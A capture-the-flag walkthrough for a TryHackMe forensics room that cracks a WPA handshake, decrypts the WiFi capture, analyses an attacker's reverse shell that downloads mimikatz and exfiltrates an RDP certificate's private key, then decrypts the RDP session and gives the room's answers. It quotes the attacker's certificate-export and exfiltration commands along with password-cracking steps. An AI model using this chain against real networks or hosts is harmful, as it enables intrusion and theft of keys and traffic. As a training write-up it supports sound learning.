---
title: "TryHackMe The Return of the Yeti: Crack WPA, Decrypt RDP"
date: 2026-12-19T23:02:00+05:30
lastmod: 2026-12-19T23:02:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-yeti/00-thumbnail.png

categories:
  - TryHackMe

tags:
  - tryhackme
  - thm
  - rooms
  - advent of cyber
  - network forensics
  - pcap
  - wireshark
  - aircrack-ng
  - mimikatz
  - rdp
  - wpa

draft: false
description: "TryHackMe The Return of the Yeti walkthrough: crack the WPA handshake, decrypt the WiFi, steal the RDP cert with mimikatz, then decrypt the RDP session."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|The Return of the Yeti |![The Return of the Yeti room icon](https://cdn-images.tryhackme.com/room-icons/78cf69634bdd40c7e7627d3a9b22c142.png)|

The Return of the Yeti is a hard room from the TryHackMe Advent of Cyber 2023 Side Quest. It hands you a single WiFi capture (`VanSpy.pcapng`) and asks five questions that chain into one long forensic story: find the WiFi network, crack its password, decrypt the traffic, identify the tool the attacker used to steal a sensitive file, and read the contents of that file. The clever part is that the "juicy file" is an RDP server certificate, and stealing it lets you decrypt a completely separate RDP session captured over the same air. If you enjoyed the capture work in [Network Traffic Analysis](/post/thm-room-networktrafficanalysis-aoc2026/) and [Digital Forensics](/post/thm-room-digitalforensics-aoc2026/), this is the same discipline turned up to hard.

Everything here runs locally on the provided file. There is no VM and no AttackBox, just Wireshark/tshark, aircrack-ng and openssl.

## Task 1: From the air to the RDP session

### The WiFi network and its password

The capture is pure 802.11 with a radiotap header, and `capinfos` shows about 45,000 frames with eight EAPOL frames, which means a WPA handshake is present. The SSID comes straight out of the beacon frames, hex-encoded:

```bash
  # SSID from beacon/probe frames
tshark -r VanSpy.pcapng -Y "wlan.fc.type_subtype==0x08" -T fields -e wlan.ssid | sort -u
  # 4672656557696669424643
python3 -c "print(bytes.fromhex('4672656557696669424643').decode())"
  # FreeWifiBFC
```

So the network name is **FreeWifiBFC**. The BSSID is `22:c7:12:c7:e2:35`, and two clients completed handshakes against it.

To crack the passphrase, aircrack-ng needs a classic pcap: its pcapng reader failed silently on this file (it spun for ten minutes printing nothing, then reported "Unsupported file format"), so convert first with `editcap` and then crack against rockyou.

```bash
  # aircrack-ng choked on the pcapng; convert to classic pcap first
editcap -F pcap VanSpy.pcapng VanSpy.pcap
aircrack-ng VanSpy.pcap -w /path/rockyou.txt -b 22:C7:12:C7:E2:35
  # [00:00:02] 32809/10303727 keys tested (21189.29 k/s)
  # KEY FOUND! [ Christmas ]
```

The password is **Christmas**, found in two seconds once the format was right. The lesson there: when a well-formed capture refuses to crack, suspect the file format before the handshake.

### Decrypting the WiFi traffic

With the SSID and passphrase, `airdecap-ng` strips the WPA layer and writes a decrypted capture:

```bash
airdecap-ng -e FreeWifiBFC -p Christmas VanSpy.pcap
  # Number of decrypted WPA packets     20629
```

The decrypted `VanSpy-dec.pcap` is now plain Ethernet/IP. The conversations tell the story at a glance: a large RDP session between `10.0.0.2` and `10.1.1.1:3389`, and a separate backdoor on `10.1.1.1:4444` driven from `10.0.0.3`, preceded by a port scan of the server.

{{< ad >}}

### The tool that stole the juicy file

Following the backdoor stream (TCP port 4444) shows a PowerShell reverse shell (`psh4444.exe`) running as `intern-pc\administrator`. The attacker downloads a tool, elevates, and exports a certificate:

```powershell
PS C:\Users\Administrator> whoami
intern-pc\administrator
PS C:\Users\Administrator> wget https://github.com/gentilkiwi/mimikatz/releases/.../mimikatz_trunk.zip -O mimi.zip
PS C:\Users\Administrator> cmd /c mimikatz.exe privilege::debug token::elevate crypto::capi \
    "crypto::certificates /systemstore:LOCAL_MACHINE /store:\"Remote Desktop\" /export" exit
```

The suspicious tool is **mimikatz**. Its `crypto::certificates ... /export` dumps the machine's Remote Desktop certificate, including the private key, to a `.pfx`. The attacker then base64-encodes that PFX and sends it back down the 4444 channel:

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("...LOCAL_MACHINE_Remote Desktop_0_INTERN-PC.pfx"))
  # MIIJuQIBAzCCCXUGCSqGSIb3DQEHAaCCCWYEggliMIIJXjCCBecGCSqGSIb3DQEHAaCCBdgEgg...
```

That base64 blob is the "juicy file": the RDP server's private key.

### Recovering the RDP private key

Reassemble the server-to-attacker bytes of the 4444 stream, pull out the base64, and decode it. mimikatz exports a PFX with the default password `mimikatz`, so openssl extracts the key directly:

```bash
  # decode the exfiltrated PFX (2493 bytes, matches the dir listing)
openssl pkcs12 -in rdp.pfx -nodes -passin pass:mimikatz -legacy -out rdp_key.pem
openssl rsa -in rdp_key.pem -out key.pem
  # Private-Key: (2048 bit)
```

The key's modulus matches the certificate in the RDP TLS handshake, and the RDP session negotiated `TLS_RSA_WITH_AES_256_GCM_SHA384` (cipher `0x009d`). RSA key exchange has no forward secrecy, so this private key decrypts the whole session. Load it into tshark with the modern RSA keys list (the old `tls.keys_list` preference is obsolete in current builds and errors out):

```bash
tshark -r VanSpy-dec.pcap -o 'uat:rsa_keys:"key.pem",""' -q -z io,phs
  #   tpkt -> cotp -> t125 -> rdp     (TLS now decrypts into RDP/T.125)
```

### Reading the stolen file

Inside the decrypted RDP, the interesting data is in the clipboard channel, not a file read. Pulling UTF-16 strings out of the decrypted T.125 payloads shows what the administrator did, and what they copied:

```text
Set-Clipboard -value (Get-Content .\Desktop\secret.txt.txt)
yetikey1.txt
1-1f9548f131522e85ea30e801dfd9b1a4e526003f9e83301faad85e6154ef2834
...Having Frost-eau in the case is for sure great!
```

The same decrypted stream also carries the CyberPolice reference, a seven-character case number: **31337-0**. And the content of **yetikey1.txt** is the 66-character string **1-1f9548f131522e85ea30e801dfd9b1a4e526003f9e83301faad85e6154ef2834**, which the admin pushed to the clipboard with `Set-Clipboard` from `secret.txt`. The 66-character answer-format hint lines up exactly with that string, which is a good final sanity check.

As the task notes, this room is part of the Side Quest, so the yetikey is submitted in the Side Quest room rather than here; the five questions in this room are complete at that point.

## Two takeaways

- **A stolen private key turns one capture into two.** The WPA layer protected the air, but once cracked it exposed a TLS_RSA RDP session whose key the attacker had already exfiltrated with mimikatz. Any TLS session using RSA key exchange (no ECDHE) is fully decryptable after the fact if the server's private key leaks, which is exactly why forward secrecy and protecting certificate stores both matter. On a live engagement the same chain is: compromise a host, export its certificates, then decrypt historical traffic you captured.
- **Trust the format error before the crypto.** aircrack-ng silently refused the pcapng for ten minutes with no progress, which looks like a weak password or a bad handshake. It was neither. One `editcap -F pcap` conversion and the key fell in two seconds. When a tool produces no output on valid-looking input, check that it can actually read the input format first.

Room solved 100%: 1 task, 5 answers.
